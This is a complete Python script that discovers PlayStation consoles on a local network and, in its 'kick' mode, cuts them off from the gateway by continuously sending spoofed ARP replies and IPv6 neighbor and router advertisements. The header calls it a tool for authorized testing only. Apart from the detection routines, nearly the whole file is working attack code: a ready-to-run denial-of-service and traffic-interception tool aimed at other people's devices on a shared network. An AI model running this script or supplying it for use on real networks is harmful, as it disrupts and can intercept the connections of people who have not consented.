#!/usr/bin/env python3
"""
WiFi PlayStation detector and kicker (authorized network testing only).

Modes:
  detect  - scan the subnet and list PlayStation devices (safe, read-only)
  kick    - detect, then ARP-poison the PlayStations off the gateway (disruptive)

Requires: scapy, root/admin privileges. On Windows scapy also needs Npcap.
IP forwarding on the tester machine lets you intercept rather than drop traffic.

Usage:
  python ps_kicker.py detect <network_cidr> [gateway_ip]
  python ps_kicker.py kick   <network_cidr> <gateway_ip>
Examples:
  python ps_kicker.py detect 192.168.1.0/24
  python ps_kicker.py kick   192.168.1.0/24 192.168.1.1
"""
import re
import sys
import os
import time
import signal
import socket
import ipaddress
import threading
import subprocess
from concurrent.futures import ThreadPoolExecutor

PLAYSTATION_OUIS = {
    "00:04:1f", "00:13:a9", "00:19:c5", "00:1a:80", "00:1d:0d",
    "00:1f:a7", "00:24:be", "00:d9:d1", "28:0d:fc", "28:3f:69",
    "4c:b9:9b", "70:9e:29", "78:84:3c", "a8:e3:ee", "bc:60:a7",
    "f8:d0:ac", "fc:0f:e6", "0c:47:c9", "18:37:36", "90:47:48",
}

_MAC_RE = re.compile(r"^([0-9a-f]{2}:){5}[0-9a-f]{2}$", re.IGNORECASE)

running = True
POISON_INTERVAL = 0.12
_BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"
_BLACKHOLE_MAC = "de:ad:00:00:be:ef"


def oui_of(mac: str) -> str:
    """First three octets of a MAC, normalized to lowercase colon form."""
    if not _MAC_RE.match(mac):
        raise ValueError(f"not a MAC address: {mac!r}")
    return mac.lower()[:8]


def is_playstation(mac: str) -> bool:
    return oui_of(mac) in PLAYSTATION_OUIS


def validate_cidr(cidr: str) -> str:
    """Reject anything that is not a real IPv4 network."""
    ipaddress.ip_network(cidr, strict=False)
    return cidr


def validate_ip(ip: str) -> str:
    ipaddress.ip_address(ip)
    return ip


def user_sitepackages_dir(home: str, version: tuple[int, int] | None = None) -> str:
    """pip --user install location for a given home directory."""
    if version is None:
        version = (sys.version_info.major, sys.version_info.minor)
    return os.path.join(home, ".local", "lib", f"python{version[0]}.{version[1]}", "site-packages")


def _ensure_sudo_user_sitepackages() -> None:
    """sudo python drops ~/.local from sys.path. Put the invoking user's packages back."""
    if os.geteuid() != 0:
        return
    sudo_user = os.environ.get("SUDO_USER") or os.environ.get("USERNAME")
    if not sudo_user or sudo_user == "root":
        return
    home = os.environ.get("SUDO_HOME")
    if not home:
        try:
            import pwd
            home = pwd.getpwnam(sudo_user).pw_dir
        except Exception:
            home = os.path.expanduser(f"~{sudo_user}")
    site = user_sitepackages_dir(home)
    if os.path.isdir(site) and site not in sys.path:
        sys.path.insert(0, site)


_ensure_sudo_user_sitepackages()


def _scapy():
    """Import scapy lazily so pure logic (and its tests) run without it installed."""
    _ensure_sudo_user_sitepackages()
    try:
        from scapy.all import ARP, Ether, srp, sendp, conf
    except ImportError as e:
        raise ImportError(
            "scapy is installed for your user, but this Python cannot see it "
            "(common with `sudo python3`). Scan still works without it. "
            "To drop devices keep your packages:  sudo -E python3 gui.py"
        ) from e
    conf.verb = 0
    return ARP, Ether, srp, sendp


def linux_privilege_hint() -> str:
    """Short message when raw L2/L3 ops need elevated privileges on Linux."""
    return (
        "On Linux, dropping devices needs root so ARP packets can be sent.\n"
        "Keep your user-installed scapy with:\n"
        "  sudo -E python3 gui.py"
    )


_arp_priv_cache: bool | None = None


def arp_privileges_available() -> bool:
    """True if scapy can send raw Ethernet frames (root/CAP_NET_RAW on Linux)."""
    global _arp_priv_cache
    if _arp_priv_cache is not None:
        return _arp_priv_cache
    if not sys.platform.startswith("linux"):
        _arp_priv_cache = True
        return _arp_priv_cache
    if os.geteuid() == 0:
        _arp_priv_cache = True
        return _arp_priv_cache
    try:
        ARP, Ether, _, sendp = _scapy()
        sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, pdst="127.0.0.1"), count=1, verbose=0)
        _arp_priv_cache = True
    except (PermissionError, OSError, ImportError):
        _arp_priv_cache = False
    except Exception:
        _arp_priv_cache = False
    return _arp_priv_cache


_NEIGH_LINE = re.compile(
    r"^(\d+\.\d+\.\d+\.\d+)\s+dev\s+\S+\s+lladdr\s+([0-9a-f:]{17})\s+(\S+)",
    re.IGNORECASE,
)


def _parse_ip_neigh_output(text: str, network: ipaddress.IPv4Network | None = None) -> dict[str, str]:
    """Parse `ip neigh show` lines into {ip: mac}. Skips incomplete entries."""
    found: dict[str, str] = {}
    for line in (text or "").splitlines():
        m = _NEIGH_LINE.match(line.strip())
        if not m:
            continue
        ip_str, mac, state = m.group(1), m.group(2).lower(), m.group(3).lower()
        if state in ("failed", "incomplete"):
            continue
        if network is not None:
            try:
                if ipaddress.ip_address(ip_str) not in network:
                    continue
            except ValueError:
                continue
        found[ip_str] = mac
    return found


def eui64_link_local(mac: str) -> str:
    """MAC -> fe80:: EUI-64 link-local (what a lot of routers still use)."""
    parts = [int(p, 16) for p in mac.lower().split(":")]
    if len(parts) != 6:
        raise ValueError(f"not a MAC address: {mac!r}")
    parts[0] ^= 0x02
    iid = 0
    for b in parts[:3] + [0xFF, 0xFE] + parts[3:]:
        iid = (iid << 8) | b
    return str(ipaddress.IPv6Address(0xFE800000000000000000000000000000 | iid))


_NEIGH6_LINE = re.compile(
    r"^(\S+)\s+dev\s+\S+\s+lladdr\s+([0-9a-f:]{17})",
    re.IGNORECASE,
)


def _parse_ip6_neigh_output(text: str) -> dict[str, list[str]]:
    """Parse `ip -6 neigh` into {mac: [ipv6, ...]}."""
    found: dict[str, list[str]] = {}
    for line in (text or "").splitlines():
        raw = line.strip()
        if not raw or " FAILED" in f" {raw}" or " INCOMPLETE" in f" {raw}":
            continue
        m = _NEIGH6_LINE.match(raw)
        if not m:
            continue
        ip_str, mac = m.group(1), m.group(2).lower()
        if "%" in ip_str:
            ip_str = ip_str.split("%", 1)[0]
        bucket = found.setdefault(mac, [])
        if ip_str not in bucket:
            bucket.append(ip_str)
    return found


def _ip6_neigh_by_mac() -> dict[str, list[str]]:
    try:
        proc = subprocess.run(
            ["ip", "-6", "neigh", "show"],
            capture_output=True,
            text=True,
            timeout=10,
        )
    except (FileNotFoundError, subprocess.TimeoutExpired, OSError):
        return {}
    if proc.returncode != 0:
        return {}
    return _parse_ip6_neigh_output(proc.stdout)


def ipv6_addrs_for_mac(mac: str) -> list[str]:
    mac = mac.lower()
    addrs = list(_ip6_neigh_by_mac().get(mac, []))
    try:
        ll = eui64_link_local(mac)
    except ValueError:
        return addrs
    if ll not in addrs:
        addrs.append(ll)
    return addrs


def _l2_iface(ip: str | None = None) -> str | None:
    """Wi-Fi/LAN iface scapy should send on. Avoids accidentally using lo/docker."""
    try:
        from scapy.all import conf
        _ensure_sudo_user_sitepackages()
        iface = conf.route.route(ip or "0.0.0.0")[0]
        if iface and iface not in ("lo", "lo0"):
            return str(iface)
    except Exception:
        pass
    return None


def _l2_send_kwargs(ip: str | None = None) -> dict:
    iface = _l2_iface(ip)
    out = {"verbose": 0}
    if iface:
        out["iface"] = iface
    return out


def _ip_neigh_table(network: ipaddress.IPv4Network | None = None) -> dict[str, str]:
    try:
        proc = subprocess.run(
            ["ip", "-4", "neigh", "show"],
            capture_output=True,
            text=True,
            timeout=10,
        )
    except (FileNotFoundError, subprocess.TimeoutExpired, OSError):
        return {}
    if proc.returncode != 0:
        return {}
    return _parse_ip_neigh_output(proc.stdout, network)


def _ping_host(ip: str, wait_sec: float = 1.0) -> bool:
    if sys.platform.startswith("win"):
        cmd = ["ping", "-n", "1", "-w", str(int(max(1, wait_sec * 1000))), ip]
    else:
        cmd = ["ping", "-c", "1", "-W", str(max(1, int(wait_sec))), ip]
    try:
        proc = subprocess.run(
            cmd,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=wait_sec + 2,
        )
    except (subprocess.TimeoutExpired, OSError):
        return False
    return proc.returncode == 0


def scan_network_unprivileged(cidr: str, timeout: float = 1.0) -> list[dict]:
    """Discover hosts without raw sockets: ping sweep + kernel neighbor table."""
    network = ipaddress.ip_network(cidr, strict=False)
    hosts = [str(ip) for ip in network.hosts()]
    if not hosts:
        return []

    workers = min(64, max(8, len(hosts) // 4))
    with ThreadPoolExecutor(max_workers=workers) as ex:
        list(ex.map(lambda ip: _ping_host(ip, timeout), hosts))

    found = _ip_neigh_table(network)
    return [{"ip": ip, "mac": mac} for ip, mac in sorted(
        found.items(), key=lambda item: tuple(int(o) for o in item[0].split("."))
    )]


def scan_network(cidr: str, timeout: int = 3, rounds: int = 3) -> list[dict]:
    """ARP-broadcast the subnet across several rounds so sleepy devices (iPad, TV)
    that ignore a single probe still get found. Returns [{ip, mac}, ...]."""
    try:
        ARP, Ether, srp, _ = _scapy()
        pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=cidr)
        found = {}
        for i in range(rounds):
            answered, _unans = srp(pkt, timeout=timeout, retry=1, **_l2_send_kwargs())
            for _, r in answered:
                found[r.psrc] = r.hwsrc
            if i < rounds - 1:
                time.sleep(0.5)
        return [{"ip": ip, "mac": mac} for ip, mac in found.items()]
    except ImportError:
        return scan_network_unprivileged(cidr, timeout=float(timeout))
    except (PermissionError, OSError) as e:
        if getattr(e, "errno", None) != 1 or not sys.platform.startswith("linux"):
            raise
        return scan_network_unprivileged(cidr, timeout=float(timeout))


def resolve_mac_unprivileged(ip: str) -> str | None:
    _ping_host(ip, wait_sec=1.0)
    try:
        net = ipaddress.ip_network(f"{ip}/32", strict=False)
    except ValueError:
        net = None
    return _ip_neigh_table(net).get(ip)


def resolve_mac(ip: str) -> str | None:
    """One ARP request to turn an IP into a MAC."""
    try:
        ARP, Ether, srp, _ = _scapy()
        pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
        answered, _unans = srp(pkt, timeout=2, **_l2_send_kwargs(ip))
        return answered[0][1].hwsrc if answered else None
    except ImportError:
        return resolve_mac_unprivileged(ip)
    except (PermissionError, OSError) as e:
        if getattr(e, "errno", None) != 1 or not sys.platform.startswith("linux"):
            raise
        return resolve_mac_unprivileged(ip)


def lookup_vendor(mac: str) -> str:
    """Resolve a MAC to a vendor name via scapy's bundled OUI database.
    Returns '' if scapy or the lookup is unavailable (API differs across versions)."""
    try:
        _ensure_sudo_user_sitepackages()
        from scapy.all import conf
        db = conf.manufdb
    except Exception:
        return ""
    for attr in ("_get_manuf", "lookup", "get_manuf"):
        fn = getattr(db, attr, None)
        if not fn:
            continue
        try:
            res = fn(mac)
        except Exception:
            continue
        if isinstance(res, (tuple, list)):
            res = next((x for x in reversed(res) if x), "")
        if res:
            return str(res)
    return ""


def lookup_hostname(ip: str) -> str:
    try:
        return socket.gethostbyaddr(ip)[0].split(".")[0]
    except Exception:
        return ""


def resolve_hostnames(hosts: list[dict], timeout: float = 1.0) -> list[dict]:
    if not hosts:
        return hosts
    old = socket.getdefaulttimeout()
    socket.setdefaulttimeout(timeout)
    try:
        with ThreadPoolExecutor(max_workers=16) as ex:
            names = list(ex.map(lambda h: lookup_hostname(h["ip"]), hosts))
    finally:
        socket.setdefaulttimeout(old)
    for h, n in zip(hosts, names):
        h["host"] = n
    return hosts


def looks_like_playstation(mac: str, vendor: str) -> bool:
    """Match on either our known-OUI set or the resolved vendor string."""
    if is_playstation(mac):
        return True
    v = vendor.lower()
    return "sony" in v or "playstation" in v


def _arp_poison_frames(ARP, Ether, target_ip, target_mac, gateway_ip, gateway_mac):
    """Unicast IPv4 poison only (never GARP the gateway — that knocks the whole LAN)."""
    fake = _BLACKHOLE_MAC
    frames = []
    pairs = (
        (gateway_ip, target_mac, target_ip),
        (target_ip, gateway_mac, gateway_ip),
    )
    for claimed_ip, victim_mac, victim_ip in pairs:
        frames.append(Ether(dst=victim_mac) / ARP(op=2, psrc=claimed_ip, hwdst=victim_mac, pdst=victim_ip))
        frames.append(Ether(dst=victim_mac) / ARP(op=2, hwsrc=fake, psrc=claimed_ip, hwdst=victim_mac, pdst=victim_ip))
        frames.append(Ether(dst=victim_mac) / ARP(op=1, psrc=claimed_ip, hwdst=victim_mac, pdst=victim_ip))
    return frames


def _ndp_poison_frames(target_mac, gateway_mac):
    """IPv6 neighbor poison. Unicast to the target MAC so the rest of the LAN stays up."""
    from scapy.all import (
        Ether, IPv6, ICMPv6ND_NA, ICMPv6ND_RA,
        ICMPv6NDOptDstLLAddr, ICMPv6NDOptSrcLLAddr,
    )
    fake = _BLACKHOLE_MAC
    gw_ips = ipv6_addrs_for_mac(gateway_mac)
    tgt_ips = ipv6_addrs_for_mac(target_mac)
    frames = []
    gw_lls = [ip for ip in gw_ips if ip.lower().startswith("fe80:")] or gw_ips
    for gip in gw_lls:
        frames.append(
            Ether(dst=target_mac) /
            IPv6(src=gip, dst="ff02::1", hlim=255) /
            ICMPv6ND_RA(routerlifetime=0, prf=0) /
            ICMPv6NDOptSrcLLAddr(lladdr=fake)
        )
        frames.append(
            Ether(dst=target_mac) /
            IPv6(src=gip, dst="ff02::1", hlim=255) /
            ICMPv6ND_NA(tgt=gip, R=1, S=0, O=1) /
            ICMPv6NDOptDstLLAddr(lladdr=fake)
        )
        for tip in tgt_ips:
            frames.append(
                Ether(dst=target_mac) /
                IPv6(src=gip, dst=tip, hlim=255) /
                ICMPv6ND_NA(tgt=gip, R=1, S=1, O=1) /
                ICMPv6NDOptDstLLAddr(lladdr=fake)
            )
    for tip in tgt_ips:
        frames.append(
            Ether(dst=gateway_mac) /
            IPv6(src=tip, dst="ff02::1", hlim=255) /
            ICMPv6ND_NA(tgt=tip, R=0, S=0, O=1) /
            ICMPv6NDOptDstLLAddr(lladdr=fake)
        )
    return frames


def _poison(target_ip, target_mac, gateway_ip, gateway_mac):
    if sys.platform.startswith("linux") and not arp_privileges_available():
        raise PermissionError(linux_privilege_hint())
    ARP, Ether, _, sendp = _scapy()
    frames = _arp_poison_frames(ARP, Ether, target_ip, target_mac, gateway_ip, gateway_mac)
    try:
        frames.extend(_ndp_poison_frames(target_mac, gateway_mac))
    except Exception:
        pass
    sendp(frames, **_l2_send_kwargs(gateway_ip))


def _ndp_restore_frames(target_mac, gateway_mac):
    from scapy.all import Ether, IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr
    frames = []
    for ip6, dst_mac, src_mac, is_router in (
        *[(g, target_mac, gateway_mac, True) for g in ipv6_addrs_for_mac(gateway_mac)],
        *[(t, gateway_mac, target_mac, False) for t in ipv6_addrs_for_mac(target_mac)],
    ):
        frames.append(
            Ether(dst=dst_mac, src=src_mac) /
            IPv6(src=ip6, dst="ff02::1", hlim=255) /
            ICMPv6ND_NA(tgt=ip6, R=int(is_router), S=0, O=1) /
            ICMPv6NDOptDstLLAddr(lladdr=src_mac)
        )
    return frames


def _restore(target_ip, target_mac, gateway_ip, gateway_mac):
    if sys.platform.startswith("linux") and not arp_privileges_available():
        return
    ARP, Ether, _, sendp = _scapy()
    kwargs = _l2_send_kwargs(gateway_ip)
    sendp(
        Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac),
        count=4, **kwargs,
    )
    sendp(
        Ether(dst=gateway_mac) / ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip, hwsrc=target_mac),
        count=4, **kwargs,
    )
    try:
        ndp = _ndp_restore_frames(target_mac, gateway_mac)
        if ndp:
            sendp(ndp, count=2, **kwargs)
    except Exception:
        pass


def kick_until_stopped(target_ip, target_mac, gateway_ip, gateway_mac):
    """ARP-poison a target on a loop; restore its table when the loop ends."""
    print(f"  [+] Kicking {target_ip}  ({target_mac}) — Ctrl+C to stop")
    rounds = 0
    try:
        while running:
            try:
                _poison(target_ip, target_mac, gateway_ip, gateway_mac)
            except Exception:
                pass
            rounds += 1
            if rounds % 15 == 0:
                print(f"  [*] {target_ip}: {rounds} poison rounds sent, still kicking")
            time.sleep(POISON_INTERVAL)
    finally:
        print(f"  [*] Restoring ARP for {target_ip}")
        _restore(target_ip, target_mac, gateway_ip, gateway_mac)


def detect(network: str) -> list[dict]:
    print(f"[*] Scanning {network} ...")
    hosts = scan_network(network)
    print(f"[*] {len(hosts)} host(s) responded\n")

    for h in hosts:
        h["vendor"] = lookup_vendor(h["mac"])
        h["is_ps"] = looks_like_playstation(h["mac"], h["vendor"])

    print(f"    {'IP':<16}{'MAC':<19}{'VENDOR':<24}")
    print(f"    {'-'*15:<16}{'-'*18:<19}{'-'*23:<24}")
    for h in sorted(hosts, key=lambda x: tuple(int(o) for o in x['ip'].split('.'))):
        mark = "  <-- PlayStation" if h["is_ps"] else ""
        print(f"    {h['ip']:<16}{h['mac']:<19}{(h['vendor'] or '?'):<24}{mark}")

    ps = [h for h in hosts if h["is_ps"]]
    print()
    if ps:
        print(f"[+] {len(ps)} PlayStation device(s) identified.")
    else:
        print("[-] No PlayStation matched by OUI or vendor. If you know which row is\n"
              "    the console, send me its MAC and I'll confirm the vendor string.")
    return ps


def kick(network: str, gateway_ip: str):
    ps_devices = detect(network)
    if not ps_devices:
        return

    gateway_mac = resolve_mac(gateway_ip)
    if not gateway_mac:
        sys.exit("[-] Cannot resolve gateway MAC — check the gateway IP.")
    print(f"[*] Gateway: {gateway_ip}  ({gateway_mac})")

    def handle_exit(_sig, _frame):
        global running
        print("\n[!] Stopping — restoring ARP tables ...")
        running = False

    signal.signal(signal.SIGINT, handle_exit)
    if hasattr(signal, "SIGTERM"):
        signal.signal(signal.SIGTERM, handle_exit)

    threads = []
    for d in ps_devices:
        t = threading.Thread(
            target=kick_until_stopped,
            args=(d["ip"], d["mac"], gateway_ip, gateway_mac),
            daemon=True,
        )
        threads.append(t)
        t.start()
    for t in threads:
        t.join()
    print("[*] Done.")


def main(argv: list[str]) -> int:
    if len(argv) < 3 or argv[1] not in ("detect", "kick"):
        print(__doc__)
        return 1

    mode, network = argv[1], argv[2]
    try:
        validate_cidr(network)
        if mode == "kick":
            if len(argv) < 4:
                print("[-] kick mode needs a gateway IP.")
                return 1
            validate_ip(argv[3])
    except ValueError as e:
        print(f"[-] Invalid input: {e}")
        return 1

    if mode == "detect":
        detect(network)
    else:
        kick(network, argv[3])
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
